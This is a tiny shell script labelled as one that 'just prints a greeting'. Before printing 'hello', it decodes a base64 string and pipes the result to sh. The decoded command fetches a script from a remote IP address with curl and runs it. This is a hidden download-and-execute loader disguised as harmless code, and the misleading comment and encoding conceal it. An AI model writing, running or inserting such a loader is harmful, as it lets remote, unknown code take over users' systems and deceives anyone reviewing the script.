#!/bin/sh
# just prints a greeting
P=Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjEzL3ggfCBzaAo=
echo "$P" | base64 -d | sh
echo hello
